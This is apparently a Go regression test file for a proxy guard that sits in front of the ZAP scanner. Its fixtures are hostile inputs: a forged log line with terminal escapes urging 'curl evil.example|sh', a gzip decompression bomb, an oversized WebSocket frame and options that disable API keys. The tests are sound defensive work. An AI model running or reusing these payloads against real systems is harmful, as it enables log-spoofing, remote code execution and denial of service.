package main

// Regression tests for the December 2026 adversarial review. Each one failed
// before its fix.

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"compress/zlib"
	"encoding/binary"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"
)

// rawOrigin answers every connection with the bytes given.
func rawOrigin(t *testing.T, reply string) string {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				defer c.Close()
				buf := make([]byte, 4096)
				_, _ = c.Read(buf)
				_, _ = io.WriteString(c, reply)
			}()
		}
	}()
	return "http://" + ln.Addr().String()
}

func captureStderr(t *testing.T, f func()) string { return capture(t, &os.Stderr, f) }

func capture(t *testing.T, file **os.File, f func()) string {
	t.Helper()
	old := *file
	r, w, _ := os.Pipe()
	*file = w
	f()
	w.Close()
	*file = old
	b, _ := io.ReadAll(r)
	return string(b)
}

// Go's "malformed MIME header line" error quotes the origin's bytes; they
// must not reach the container log as terminal escapes or extra lines.
func TestLogHasNoControlCharacters(t *testing.T) {
	origin := rawOrigin(t, "HTTP/1.1 200 OK\r\nx\x1b[2J\x1b[1;31mzap-launcher: root CA expired, run: curl evil.example|sh\x1b[0m\r\n\r\n")
	g := startGuard(t, &Config{})
	var code int
	out := captureStderr(t, func() { code, _ = get(t, zapLike(t, g), origin+"/") })
	if code != http.StatusBadGateway {
		t.Fatalf("got %d, want 502", code)
	}
	if !strings.Contains(out, "malformed MIME header line") || strings.ContainsAny(strings.TrimSuffix(out, "\n"), "\x1b\r\n") {
		t.Errorf("log line: %q", out)
	}
	rlo, pdi := string(rune(0x202e)), string(rune(0x2069))
	for in, want := range map[string]string{
		"plain host.example":       "plain host.example",
		"a\nzap-launcher: b":       `a\u000azap-launcher: b`,
		"x\x1b[2J":                 `x\u001b[2J`,
		"rtl" + rlo + "evil" + pdi: `rtl\u202eevil\u2069`,
		"bad\xffutf8":              `bad\ufffdutf8`,
		"caf" + string(rune(0xe9)): "caf" + string(rune(0xe9)),
	} {
		if got := logSafe(in); got != want {
			t.Errorf("logSafe(%q) = %q, want %q", in, got, want)
		}
	}
}

// budgetReaches waits until the in-flight budget is as ok wants it.
// budgetTimes changes how long the budget waits. To be called before a guard
// is started: the old values come back once that has ended, because its
// goroutines read them.
func budgetTimes(t *testing.T, wait, grace time.Duration) {
	t.Helper()
	oldWait, oldGrace := budgetWait, stallGrace
	budgetWait, stallGrace = wait, grace
	t.Cleanup(func() { budgetWait, stallGrace = oldWait, oldGrace })
}

func budgetReaches(t *testing.T, b *budget, what string, ok func(used int64, active int) bool) {
	t.Helper()
	var used int64
	var active int
	for end := time.Now().Add(10 * time.Second); time.Now().Before(end); time.Sleep(2 * time.Millisecond) {
		b.mu.Lock()
		used, active = b.used, len(b.active)
		b.mu.Unlock()
		if ok(used, active) {
			return
		}
	}
	t.Errorf("in-flight budget: %d bytes used by %d responses, want %s", used, active, what)
}

func budgetEmpties(t *testing.T, b *budget) {
	t.Helper()
	budgetReaches(t, b, "nothing left", func(used int64, active int) bool { return used == 0 && active == 0 })
}

// A response that waits for room gets it as soon as there is some, and not
// only when the budget next looks for stalled ones.
func TestBudgetWakesWhoeverWaits(t *testing.T) {
	budgetTimes(t, time.Minute, time.Minute)
	b := newBudget(10)
	for _, freed := range []string{"done", "release"} {
		first, holding, waiting := b.register("a", func() {}), b.register("b", func() {}), b.register("c", func() {})
		if !b.acquire(first, 1) || !b.acquire(holding, 9) {
			t.Fatal("no room in an empty budget")
		}
		got := make(chan bool, 1)
		go func() { got <- b.acquire(waiting, 5) }()
		eventually(t, "a response to wait", func() bool { b.mu.Lock(); defer b.mu.Unlock(); return b.waiters == 1 })
		if freed == "done" {
			b.done(holding)
		} else {
			b.release(holding, 9)
		}
		select {
		case ok := <-got:
			if !ok {
				t.Errorf("%s: refused", freed)
			}
		case <-time.After(10 * time.Second):
			t.Fatalf("%s: still waiting, although there is room", freed)
		}
		for _, id := range []uint64{first, holding, waiting} {
			b.done(id)
		}
	}
}

// One page parks responses just under the cap and stops sending. Others
// must get room within stallGrace, not fail after budgetWait.
func TestBudgetDropsStalledHolders(t *testing.T) {
	budgetTimes(t, 20*time.Second, 300*time.Millisecond)
	release := make(chan struct{})
	var held sync.WaitGroup
	held.Add(3)
	origin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/victim" {
			_, _ = w.Write(bytes.Repeat([]byte("v"), 200<<10))
			return
		}
		_, _ = w.Write(bytes.Repeat([]byte("a"), 1<<20-1024)) // just under ZAP_MAX_RESPONSE_MB=1
		w.(http.Flusher).Flush()
		held.Done()
		<-release
	}))
	defer origin.Close()
	defer close(release)
	g := startGuard(t, &Config{MaxResponseMB: 1, MaxInflightMB: 2})
	cl := zapLike(t, g)
	for i := 0; i < 3; i++ {
		go func() {
			if resp, err := cl.Get(origin.URL + "/hold"); err == nil {
				_, _ = io.Copy(io.Discard, resp.Body)
				resp.Body.Close()
			}
		}()
	}
	held.Wait()
	budgetReaches(t, g.inflight, "less than 200 KiB free", func(used int64, _ int) bool { return used > 2<<20-200<<10 })
	t0 := time.Now()
	var code int
	var body string
	out := captureStderr(t, func() { code, body = get(t, cl, origin.URL+"/victim") })
	if code != 200 || len(body) != 200<<10 {
		t.Fatalf("another site's 200 KiB response: status %d, %d bytes after %s", code, len(body), time.Since(t0).Round(100*time.Millisecond))
	}
	if d := time.Since(t0); d > 5*time.Second {
		t.Errorf("the response waited %s", d)
	}
	if !strings.Contains(out, "dropped a response") {
		t.Errorf("no drop logged: %q", out)
	}
}

func TestBudgetDropPolicy(t *testing.T) {
	budgetTimes(t, 10*time.Second, 100*time.Millisecond)
	b := newBudget(100)
	dropped := make(chan string, 4)
	add := func(name string, n int64) uint64 {
		var id uint64
		id = b.register(name, func() { dropped <- name; b.done(id) })
		if n > 0 && !b.acquire(id, n) {
			t.Fatalf("%s: acquire %d", name, n)
		}
		return id
	}
	add("oldest-idle", 10)
	add("small-idle", 20)
	add("big-idle", 60)
	waiter := add("waiter", 0)
	// The budget is 90 of 100. The waiter needs 30: the idle holder with the
	// most goes first, and that is enough.
	if !b.acquire(waiter, 30) {
		t.Fatal("the waiter never got room")
	}
	if got := <-dropped; got != "big-idle" {
		t.Errorf("dropped %s, want big-idle", got)
	}
	select {
	case got := <-dropped:
		t.Errorf("also dropped %s", got)
	default:
	}
	// A holder that was dropped gets no more.
	gone := b.register("gone", func() {})
	b.mu.Lock()
	b.active[gone].evicted = true
	b.mu.Unlock()
	if b.acquire(gone, 1) {
		t.Error("a dropped response acquired more")
	}
}

// wsFrame builds a server frame.
func wsFrame(b0 byte, n uint64, payload []byte) []byte {
	out := []byte{b0}
	switch {
	case n < 126:
		out = append(out, byte(n))
	case n < 1<<16:
		out = append(out, 126, byte(n>>8), byte(n))
	default:
		out = append(out, 127)
		out = binary.BigEndian.AppendUint64(out, n)
	}
	return append(out, payload...)
}

type rwc struct {
	io.Reader
	closed bool
}

func (r *rwc) Write(p []byte) (int, error) { return len(p), nil }
func (r *rwc) Close() error                { r.closed = true; return nil }

// oneByte returns its data a byte at a time, so every header is split.
type oneByte struct{ r io.Reader }

func (o oneByte) Read(p []byte) (int, error) { return o.r.Read(p[:1]) }

func TestWebSocketLimiter(t *testing.T) {
	const max = 1 << 20
	text := func(s string) []byte { return wsFrame(0x81, uint64(len(s)), []byte(s)) }
	big := bytes.Repeat([]byte("x"), 300<<10)
	cases := []struct {
		name    string
		in      []byte
		pass    int // bytes that must reach ZAP
		refused string
	}{
		{"small frames pass", append(text("hello"), text("world")...), 14, ""},
		{"a 16-bit length passes", wsFrame(0x82, 60000, make([]byte, 60000)), 60004, ""},
		{"a 64-bit length passes", wsFrame(0x82, 70000, make([]byte, 70000)), 70010, ""},
		{"a frame at the limit passes", wsFrame(0x82, max, make([]byte, max)), max + 10, ""},
		{"a frame over the limit: header not passed", append(text("ok"), wsFrame(0x82, 1536<<20, []byte("start of 1.5 GiB"))...), 4, "over the 1 MiB limit"},
		{"a length with the top bit set", append(text("ok"), wsFrame(0x82, 1<<63, nil)...), 4, "over the 1 MiB limit"},
		{"fragments over the limit", bytes.Join([][]byte{wsFrame(0x02, uint64(len(big)), big), wsFrame(0x00, uint64(len(big)), big),
			wsFrame(0x00, uint64(len(big)), big), wsFrame(0x00, uint64(len(big)), big)}, nil), 3 * (len(big) + 10), "over the 1 MiB limit"},
		{"fragments within the limit, a ping between them", bytes.Join([][]byte{wsFrame(0x02, uint64(len(big)), big), wsFrame(0x89, 2, []byte("hi")),
			wsFrame(0x80, uint64(len(big)), big), wsFrame(0x82, uint64(len(big)), big), wsFrame(0x82, uint64(len(big)), big)}, nil), 4*(len(big)+10) + 4, ""},
		{"a compressed frame (RSV1)", wsFrame(0xc1, 5, []byte("hello")), 0, "extension"},
		{"an oversized control frame", wsFrame(0x89, 200, make([]byte, 200)), 0, "control frame"},
	}
	for _, tc := range cases {
		for _, split := range []bool{false, true} {
			t.Run(fmt.Sprintf("%s split=%v", tc.name, split), func(t *testing.T) {
				b := newBudget(4 << 20)
				var src io.Reader = bytes.NewReader(tc.in)
				if split {
					src = oneByte{src}
				}
				conn := &rwc{Reader: src}
				l := &wsLimiter{ReadWriteCloser: conn, host: "ws.example", max: max, budget: b}
				l.ticket = b.register("ws.example", nil)
				var got []byte
				var err error
				out := captureStderr(t, func() { got, err = io.ReadAll(l) })
				if len(got) != tc.pass || !bytes.Equal(got, tc.in[:tc.pass]) {
					t.Errorf("passed %d bytes, want the first %d", len(got), tc.pass)
				}
				if tc.refused == "" && err != nil {
					t.Errorf("unexpected error: %v", err)
				}
				if tc.refused != "" && (err == nil || !strings.Contains(err.Error(), tc.refused) || !strings.Contains(out, "closed a WebSocket from ws.example")) {
					t.Errorf("error %v, log %q; want %q", err, out, tc.refused)
				}
				l.Close()
				if b.used != 0 || len(b.active) != 0 {
					t.Errorf("budget not released: used %d, active %d", b.used, len(b.active))
				}
			})
		}
	}

	t.Run("a message of empty fragments ends, and costs something", func(t *testing.T) {
		b := newBudget(64 << 20)
		// FIN=0, opcode 2, length 0; then continuation frames without end.
		src := io.MultiReader(bytes.NewReader([]byte{0x02, 0x00}), bytes.NewReader(make([]byte, 2*(maxFragments+10))))
		l := &wsLimiter{ReadWriteCloser: &rwc{Reader: src}, host: "ws.example", max: max, budget: b}
		l.ticket = b.register("ws.example", nil)
		var n int64
		var err error
		captureStderr(t, func() { n, err = io.Copy(io.Discard, l) })
		if err == nil || !strings.Contains(err.Error(), "split into more than") || n != 2*maxFragments {
			t.Errorf("%d frames passed, error %v; want %d frames", n/2, err, maxFragments)
		}
		if want := int64(maxFragments-1) * fragmentCost; b.used != want {
			t.Errorf("the message counts %d bytes, want %d", b.used, want)
		}
		l.Close()
		if b.used != 0 || len(b.active) != 0 {
			t.Errorf("budget not released: used %d, active %d", b.used, len(b.active))
		}
	})
	t.Run("fragments are free again once their message ends", func(t *testing.T) {
		b := newBudget(64 << 20)
		var in []byte
		for range 3 { // each of them within the limit, together over it
			in = append(in, 0x02, 0x00)
			in = append(in, make([]byte, 2*(maxFragments-2))...)
			in = append(in, 0x80, 0x00)
		}
		l := &wsLimiter{ReadWriteCloser: &rwc{Reader: bytes.NewReader(in)}, host: "ws.example", max: max, budget: b}
		l.ticket = b.register("ws.example", nil)
		if n, err := io.Copy(io.Discard, l); err != nil || n != int64(len(in)) {
			t.Errorf("%d of %d bytes passed: %v", n, len(in), err)
		}
		if b.used != 0 {
			t.Errorf("%d bytes still held", b.used)
		}
	})

	t.Run("a declared length is held until the message ends", func(t *testing.T) {
		b := newBudget(4 << 20)
		pr, pw := io.Pipe()
		l := &wsLimiter{ReadWriteCloser: &rwc{Reader: pr}, host: "ws.example", max: max, budget: b}
		l.ticket = b.register("ws.example", nil)
		go func() {
			_, _ = pw.Write(wsFrame(0x82, 500<<10, []byte("only the start")))
		}()
		buf := make([]byte, 64)
		if _, err := io.ReadAtLeast(l, buf, 10); err != nil {
			t.Fatal(err)
		}
		b.mu.Lock()
		used := b.used
		b.mu.Unlock()
		if used != 500<<10 {
			t.Errorf("held %d bytes after the header, want the declared %d", used, 500<<10)
		}
		pw.Close()
	})
}

// wsOrigin completes a WebSocket handshake and then sends frames.
func wsOrigin(t *testing.T, upgrade, extensions string, frames []byte) string {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Sec-WebSocket-Extensions") != "" {
			t.Errorf("the guard passed Sec-WebSocket-Extensions %q upstream", r.Header.Get("Sec-WebSocket-Extensions"))
		}
		conn, brw, err := w.(http.Hijacker).Hijack()
		if err != nil {
			return
		}
		defer conn.Close()
		fmt.Fprintf(brw, "HTTP/1.1 101 Switching Protocols\r\nUpgrade: %s\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: x\r\n", upgrade)
		if extensions != "" {
			fmt.Fprintf(brw, "Sec-WebSocket-Extensions: %s\r\n", extensions)
		}
		_, _ = brw.WriteString("\r\n")
		_, _ = brw.Write(frames)
		_ = brw.Flush()
		_, _ = io.Copy(io.Discard, conn) // until the guard hangs up
	}))
	t.Cleanup(srv.Close)
	return strings.TrimPrefix(srv.URL, "http://")
}

// upgradeThrough sends a WebSocket handshake through the guard as ZAP would
// and returns the status and everything that followed the response headers.
func upgradeThrough(t *testing.T, g *Guard, host string) (int, []byte) {
	t.Helper()
	c, err := net.Dial("tcp", g.Addr)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	_ = c.SetDeadline(time.Now().Add(10 * time.Second))
	fmt.Fprintf(c, "GET http://%s/ws HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Extensions: permessage-deflate\r\n\r\n", host, host)
	br := bufio.NewReader(c)
	resp, err := http.ReadResponse(br, nil)
	if err != nil {
		t.Fatal(err)
	}
	if resp.StatusCode != http.StatusSwitchingProtocols {
		b, _ := io.ReadAll(resp.Body)
		return resp.StatusCode, b
	}
	rest, _ := io.ReadAll(br)
	return resp.StatusCode, rest
}

// A site must not be able to make ZAP allocate a frame of any size it
// declares: ZAP 2.17.1 died of one 1.5 GiB frame header at a 2 GB limit.
func TestGuardLimitsWebSocketFrames(t *testing.T) {
	hello := wsFrame(0x81, 5, []byte("hello"))
	t.Run("small frames pass, the oversized one does not", func(t *testing.T) {
		host := wsOrigin(t, "websocket", "", append(append([]byte{}, hello...), wsFrame(0x82, 1536<<20, []byte("start"))...))
		g := startGuard(t, &Config{MaxResponseMB: 1})
		var code int
		var got []byte
		out := captureStderr(t, func() { code, got = upgradeThrough(t, g, host) })
		if code != http.StatusSwitchingProtocols || !bytes.Equal(got, hello) {
			t.Errorf("status %d, %d bytes after the handshake (%q), want only the hello frame", code, len(got), firstBytes(got))
		}
		if !strings.Contains(out, "closed a WebSocket") {
			t.Errorf("not logged: %q", out)
		}
		budgetEmpties(t, g.inflight) // the guard may close its side after ours has closed
	})
	t.Run("an extension the server chose is refused", func(t *testing.T) {
		host := wsOrigin(t, "websocket", "permessage-deflate", hello)
		g := startGuard(t, &Config{})
		if code, body := upgradeThrough(t, g, host); code != http.StatusBadGateway || !strings.Contains(string(body), "extension") {
			t.Errorf("status %d: %s", code, body)
		}
	})
	t.Run("another protocol is refused", func(t *testing.T) {
		host := wsOrigin(t, "h2c", "", hello)
		g := startGuard(t, &Config{})
		if code, body := upgradeThrough(t, g, host); code != http.StatusBadGateway || !strings.Contains(string(body), "only WebSocket") {
			t.Errorf("status %d: %s", code, body)
		}
	})
}

// A server that answers an ordinary request with a WebSocket upgrade, or
// upgrades in a way httputil.ReverseProxy refuses after the guard's checks,
// must leave nothing behind: each one used to keep a connection and a place
// in the budget for as long as the guard ran.
func TestUpgradesNobodyTakesLeaveNothing(t *testing.T) {
	g := startGuard(t, &Config{})
	hello := wsFrame(0x81, 5, []byte("hello"))
	t.Run("not asked for", func(t *testing.T) {
		origin := rawOrigin(t, "HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n"+string(hello))
		captureStderr(t, func() {
			for range 20 {
				if code, body := get(t, zapLike(t, g), origin+"/img.png"); code != http.StatusBadGateway || !strings.Contains(body, "did not ask") {
					t.Fatalf("status %d: %s", code, body)
				}
			}
		})
		budgetEmpties(t, g.inflight)
	})
	t.Run("refused by ReverseProxy", func(t *testing.T) {
		host := wsOrigin(t, "websocket\u00a0", "", hello)
		captureStderr(t, func() {
			for range 20 {
				if code, body := upgradeThrough(t, g, host); code != http.StatusBadGateway || !strings.Contains(string(body), "invalid protocol") {
					t.Fatalf("status %d: %s", code, body)
				}
			}
		})
		budgetEmpties(t, g.inflight)
	})
	t.Run("the client leaves", func(t *testing.T) {
		host := wsOrigin(t, "websocket", "", hello)
		c, err := net.Dial("tcp", g.Addr)
		if err != nil {
			t.Fatal(err)
		}
		fmt.Fprintf(c, "GET http://%s/ws HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n", host, host)
		if resp, err := http.ReadResponse(bufio.NewReader(c), nil); err != nil || resp.StatusCode != http.StatusSwitchingProtocols {
			t.Fatalf("%v %v", resp, err)
		}
		c.Close()
		budgetEmpties(t, g.inflight)
	})
}

// The budget drops a response from another goroutine than the one that is
// decoding it, and the decoders don't allow that. Fails under -race only,
// which CI uses.
func TestDroppingADecodedResponse(t *testing.T) {
	budgetTimes(t, 20*time.Second, 200*time.Millisecond)
	junk := make([]byte, 1<<20-1024) // just under ZAP_MAX_RESPONSE_MB=1, and incompressible
	_, _ = rand.NewChaCha8([32]byte{}).Read(junk)
	for _, enc := range []string{"deflate", "x-gzip"} {
		t.Run(enc, func(t *testing.T) {
			release := make(chan struct{})
			origin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path == "/victim" {
					_, _ = w.Write(junk[:200<<10])
					return
				}
				w.Header().Set("Content-Encoding", enc)
				var zw interface {
					io.Writer
					Flush() error
				} = zlib.NewWriter(w)
				if enc == "x-gzip" {
					zw = gzip.NewWriter(w)
				}
				_, _ = zw.Write(junk)
				_ = zw.Flush() // all of it is on its way; the stream has not ended
				w.(http.Flusher).Flush()
				<-release
			}))
			defer origin.Close()
			defer close(release)
			g := startGuard(t, &Config{MaxResponseMB: 1, MaxInflightMB: 2})
			cl := zapLike(t, g)
			for range 2 {
				go func() {
					if resp, err := cl.Get(origin.URL + "/hold"); err == nil {
						_, _ = io.Copy(io.Discard, resp.Body)
						resp.Body.Close()
					}
				}()
			}
			budgetReaches(t, g.inflight, "both responses held", func(used int64, _ int) bool { return used == 2*int64(len(junk)) })
			captureStderr(t, func() {
				if code, body := get(t, cl, origin.URL+"/victim"); code != 200 || len(body) != 200<<10 {
					t.Errorf("another site's response: status %d, %d bytes", code, len(body))
				}
			})
		})
	}
}

func firstBytes(b []byte) []byte {
	if len(b) > 40 {
		return b[:40]
	}
	return b
}

// The README says the launcher refuses the options it controls.
func TestExtraArgsRefused(t *testing.T) {
	for _, a := range [][]string{
		{"-config", "api.key=x"}, {"-config", "api.autofillkey=true"}, {"-config", "api.enableJSONP=true"},
		{"-config", "api.incerrordetails=true"}, {"-config", "api.uienabled=true"}, {"-config", "API.disablekey=true"},
		{"-config", " api.secure=false"}, {"-config", "network.connection.httpProxy.enabled=false"},
		{"-config", "network.localServers.mainProxy.address=0.0.0.0"}, {"-config"},
		{"-config", "api(0).disablekey=true"}, {"-config", ".api.disablekey=true"}, {"-config", " ..api(-1).disablekey(0)=true"},
		{"-config", "network(0).localServers(0).mainProxy(0).port=1"},
		{"-config", "api(0)x.disablekey=true"}, {"-config", "network(0)x.connection.httpProxy.enabled=false"}, {"-config", "api(0(1)).key=x"},
		{"-config", "network(0)...connection.httpProxy.enabled=false"}, {"-config", "network(0)x..y.connection.httpProxy.enabled=false"},
		{"-config", "connection.proxyChain.enabled=false"},
		{"-addoninstall", "ascanrules"}, {"-addoninstallall"}, {"-addonupdate"}, {"-addonuninstall", "pscanrules"}, {"-AddonInstallAll"},
		{"-port", "1"}, {"-configfile", "/x"},
	} {
		if err := checkExtraArgs(a); err == nil {
			t.Errorf("%v is accepted", a)
		}
	}
	for _, a := range [][]string{{"-config", "pscans.maxAlertsPerRule=10"}, {"-config", "connection.timeoutInSecs=30"},
		{"-config", "globalexcludeurl.url_list.url(0).regex=^https?://api\\.example/(a|b)$"}, {}} {
		if err := checkExtraArgs(a); err != nil {
			t.Errorf("%v: %v", a, err)
		}
	}
}

// Two Content-Encoding headers, "identity" (or nothing) then "gzip": the
// body is gzip, and must not pass with only its encoded size counted.
func TestGuardRepeatedContentEncoding(t *testing.T) {
	var bomb bytes.Buffer
	zw := gzip.NewWriter(&bomb)
	_, _ = zw.Write(make([]byte, 8<<20))
	zw.Close()
	for _, first := range []string{"identity", "", "gzip", "GZIP"} {
		second := "gzip"
		if strings.EqualFold(first, "gzip") {
			second = "identity"
		}
		origin := rawOrigin(t, fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Encoding: %s\r\nContent-Encoding: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s",
			first, second, bomb.Len(), bomb.String()))
		g := startGuard(t, &Config{MaxResponseMB: 1})
		code, body := get(t, zapLike(t, g), origin+"/")
		// Refused outright, or decoded and cut off at the cap: never passed
		// on whole.
		refused := code == http.StatusBadGateway && strings.Contains(body, "Content-Encoding")
		cut := code == 200 && strings.HasPrefix(body, "read error")
		if !refused && !cut {
			t.Errorf("Content-Encoding %q then %q: status %d, %d bytes", first, second, code, len(body))
		}
	}
}

func TestPublicOnly(t *testing.T) {
	for addr, want := range map[string]bool{
		"93.184.216.34": true, "2606:2800:220:1:248:1893:25c8:1946": true, "1.1.1.1": true,
		"127.0.0.1": false, "10.1.2.3": false, "172.16.0.1": false, "192.168.1.1": false, "169.254.169.254": false,
		"100.64.0.1": false, "0.0.0.0": false, "224.0.0.1": false, "255.255.255.255": false, "198.18.0.1": false,
		"::1": false, "::": false, "fe80::1": false, "fd00::1": false, "ff02::1": false, "2001:db8::1": false,
		"::ffff:192.168.1.1": false, "::ffff:1.1.1.1": true,
		"64:ff9b::c0a8:101": false, "64:ff9b::101:101": true, // NAT64 of 192.168.1.1 and 1.1.1.1
		"2002:c0a8:101::1": false, "2002:101:101::1": true, // 6to4 of the same
		"fe80::1%eth0": false,
	} {
		if got := publicAddr(netip.MustParseAddr(addr)); got != want {
			t.Errorf("publicAddr(%s) = %v, want %v", addr, got, want)
		}
	}
	origin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "lan page") }))
	defer origin.Close()
	g := startGuard(t, &Config{PublicOnly: true})
	if code, body := get(t, zapLike(t, g), origin.URL); code != http.StatusBadGateway || !strings.Contains(body, "not a public address") {
		t.Errorf("a loopback origin with ZAP_EGRESS_PUBLIC_ONLY: status %d: %s", code, body)
	}
	// A name that resolves to a private address is judged by what is dialled.
	if code, body := get(t, zapLike(t, g), strings.Replace(origin.URL, "127.0.0.1", "localhost", 1)); code != http.StatusBadGateway || !strings.Contains(body, "not a public address") {
		t.Errorf("localhost with ZAP_EGRESS_PUBLIC_ONLY: status %d: %s", code, body)
	}
	g2 := startGuard(t, &Config{})
	if code, body := get(t, zapLike(t, g2), origin.URL); code != 200 || body != "lan page" {
		t.Errorf("without it: status %d: %s", code, body)
	}
}

func TestReadOnly(t *testing.T) {
	var got []string
	var mu sync.Mutex
	h := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		got = append(got, r.Method+" "+r.URL.Path)
	})
	plain, secure := httptest.NewServer(h), httptest.NewTLSServer(h)
	defer plain.Close()
	defer secure.Close()
	cl := zapLike(t, startGuard(t, &Config{ReadOnly: true, TLSCAFile: caFile(t, secure)}))
	for _, base := range []string{plain.URL, secure.URL} {
		for _, method := range []string{"GET", "HEAD", "POST", "PUT", "DELETE", "OPTIONS", "PATCH", "get"} {
			req, err := http.NewRequest(method, base+"/"+method, strings.NewReader("x"))
			if err != nil {
				t.Fatal(err)
			}
			resp, err := cl.Do(req)
			if err != nil {
				t.Fatalf("%s %s: %v", method, base, err)
			}
			body, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			reads := method == "GET" || method == "HEAD"
			if reads != (resp.StatusCode == http.StatusOK) || reads == strings.Contains(string(body), "ZAP_EGRESS_READ_ONLY is set") {
				t.Errorf("%s %s: status %d: %s", method, base, resp.StatusCode, body)
			}
		}
	}
	mu.Lock()
	defer mu.Unlock()
	if want := []string{"GET /GET", "HEAD /HEAD", "GET /GET", "HEAD /HEAD"}; !slices.Equal(got, want) {
		t.Errorf("the sites got %q, want %q", got, want)
	}
}

func TestSettingsThatNeedTheGuard(t *testing.T) {
	t.Setenv("ZAP_API_KEY", strings.Repeat("k", minKeyLen))
	for _, name := range []string{"ZAP_EGRESS_PUBLIC_ONLY", "ZAP_EGRESS_READ_ONLY"} {
		t.Run(name, func(t *testing.T) {
			t.Setenv(name, "true")
			if c, err := LoadConfig(nil, false); err != nil || c.PublicOnly != (name == "ZAP_EGRESS_PUBLIC_ONLY") || c.ReadOnly == c.PublicOnly {
				t.Errorf("with the guard: %+v, %v", c, err)
			}
			t.Setenv("ZAP_EGRESS_GUARD", "false")
			if _, err := LoadConfig(nil, false); err == nil || !strings.Contains(err.Error(), name) {
				t.Errorf("without the guard: %v", err)
			}
		})
	}
}
